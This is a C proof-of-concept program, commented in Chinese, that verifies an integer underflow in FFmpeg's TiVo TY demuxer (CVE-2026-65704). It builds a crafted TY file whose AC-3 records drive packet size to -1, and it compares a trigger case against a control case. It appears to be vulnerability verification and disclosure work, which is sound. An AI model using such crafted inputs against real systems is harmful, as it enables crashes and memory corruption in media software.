/*
 * CVE-2026-65704 运行验证 PoC — TiVo TY 复用器 Series2 AC-3 帧长处理整数下溢
 *
 * 缺陷：libavformat/ty.c:575-577
 *     if (ty->ac3_pkt_size + pkt->size > AC3_PKT_LENGTH) {   // 1536
 *         pkt->size -= 2;                                    // pkt->size 为 1 时变 -1
 *         ty->ac3_pkt_size = 0;
 *     }
 * 判据是「累计量 + 本包 > 1536」，但减法没有下限保护。先喂一个正好把
 * ac3_pkt_size 累到 1536 的包（1536 > 1536 为假，走 else 累加），再喂一个
 * 1 字节的包（1536 + 1 > 1536 为真），pkt->size 由 1 变 -1，负长度进入下游。
 *
 * 等价性：OH third_party_ffmpeg(0a0c4dd33c) 的 libavformat/ty.c 与上游 n7.1.1
 * 逐字节一致；上游修复 de771b8 前置 size 检查。
 *
 * 本文件自行生成最小 TY 流，不需要外部样本：
 *   - chunk 布局：chunk[0]=记录数，chunk+4 起每条 16 字节头，数据区自 4+16*n 起；
 *   - 头部编码：rec_size = ((h[0]<<8|h[1])<<4) | (h[2]>>4)，subrec = h[2]&0x0f，
 *     rec_type = h[3]；h[0] 最高位为 0 表示非扩展头；
 *   - 探测需要同时出现 0xbe0（subrec=0xB,type=0xE0 → Series2）与
 *     0x9c0（subrec=9,type=0xC0 → AC-3），否则 ty_read_header 返回 EIO。
 *
 * 用法：./poc_ty trigger|control
 *   trigger: 记录 [1536, 1, …] → pkt->size 变 -1（av_read_frame 返回负长度包）
 *   control: 记录 [1536, 100, …] → pkt->size = 98，正常
 * 判读：trigger 打印 size<0 或在下游解析/拷贝时被 ASan 捕获；control 恒为正值。
 *       补丁版（前置 size<2 检查）对同一 trigger 输入拒绝该记录、无负长度包。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavformat/avformat.h>
#include <libavutil/error.h>

#define CHUNK_SIZE (128 * 1024)
#define AC3_PKT_LENGTH 1536

static void set_rec(uint8_t *buf, int index, int rec_size, int subrec, int rec_type)
{
    uint8_t *h = buf + 4 + index * 16;
    h[0] = (rec_size >> 12) & 0x7f;          /* 最高位保持 0：非扩展头 */
    h[1] = (rec_size >> 4) & 0xff;
    h[2] = ((rec_size & 0x0f) << 4) | (subrec & 0x0f);
    h[3] = rec_type;
}

/* 生成一整个 chunk；second_size 是第二条音频记录的长度（trigger 传 1）。 */
static uint8_t *build_ty(int second_size)
{
    uint8_t *buf = calloc(1, CHUNK_SIZE);
    if (!buf) {
        return NULL;
    }
    const int num_recs = 5;
    buf[0] = num_recs;                        /* chunk[3]&0x80 == 0 → 8 位记录数 */

    /* 1: 把 ac3_pkt_size 精确累到 1536（1536 > 1536 为假，走 else） */
    set_rec(buf, 0, AC3_PKT_LENGTH, 0x02, 0xC0);
    /* 2: 1 字节包 → 1536 + 1 > 1536 成立 → pkt->size = -1 */
    set_rec(buf, 1, second_size, 0x02, 0xC0);
    /* 3/4: 探测标记，缺一不可（Series2 + AC-3） */
    set_rec(buf, 2, 16, 0x0B, 0xE0);
    set_rec(buf, 3, 16, 0x09, 0xC0);
    /* 5: 填充，满足 num_recs >= 5 */
    set_rec(buf, 4, 16, 0x02, 0xC0);

    /* 数据区按头部顺序排布 */
    int pos = 4 + num_recs * 16;
    for (int i = 0; i < 2; i++) {
        pos += (i == 0) ? AC3_PKT_LENGTH : second_size;
    }
    pos += 16 * 3;
    if (pos > CHUNK_SIZE) {
        free(buf);
        return NULL;
    }
    return buf;
}

int main(int argc, char **argv)
{
    if (argc != 2 || (strcmp(argv[1], "trigger") && strcmp(argv[1], "control"))) {
        fprintf(stderr, "usage: %s trigger|control\n", argv[0]);
        return 2;
    }
    const int second_size = strcmp(argv[1], "control") ? 1 : 100;

    uint8_t *ty = build_ty(second_size);
    if (!ty) {
        fprintf(stderr, "build_ty failed\n");
        return 3;
    }

    const char *path = "poc_ty_sample.ty";
    FILE *fp = fopen(path, "wb");
    if (!fp) {
        fprintf(stderr, "cannot write %s\n", path);
        free(ty);
        return 4;
    }
    fwrite(ty, 1, CHUNK_SIZE, fp);
    fclose(fp);
    free(ty);

    AVFormatContext *fmt = avformat_alloc_context();
    if (!fmt) {
        return 5;
    }
    int ret = avformat_open_input(&fmt, path, NULL, NULL);
    if (ret < 0) {
        char err[128];
        av_strerror(ret, err, sizeof(err));
        printf("case=ty_%s open_failed=%s\n", argv[1], err);
        return 6;
    }
    printf("case=ty_%s fmt=%s series=%s\n", argv[1], fmt->iformat->name,
           fmt->nb_streams > 1 ? "2-streams" : "?");
    ret = avformat_find_stream_info(fmt, NULL);
    printf("case=ty_%s find_stream_info=%d\n", argv[1], ret);

    AVPacket *pkt = av_packet_alloc();
    int read_cnt = 0;
    while (av_read_frame(fmt, pkt) >= 0) {
        read_cnt++;
        printf("case=ty_%s pkt#%d stream=%d size=%d\n", argv[1], read_cnt, pkt->stream_index, pkt->size);
        if (pkt->size < 0) {
            /* 下游任何按 pkt->size 分配/拷贝的消费者都会拿到 2^64-1 量级长度；
             * 这里用 libav 自己的 av_packet_ref 让该长度走一次真实路径。 */
            AVPacket *dup = av_packet_alloc();
            int r = av_packet_ref(dup, pkt);
            printf("case=ty_%s negative_size_packet ref_ret=%d ref_size=%d\n",
                   argv[1], r, dup ? dup->size : -999);
            av_packet_free(&dup);
        }
        av_packet_unref(pkt);
        if (read_cnt > 8) {
            break;
        }
    }
    printf("case=ty_%s total_pkts=%d\n", argv[1], read_cnt);

    av_packet_free(&pkt);
    avformat_close_input(&fmt);
    return 0;
}
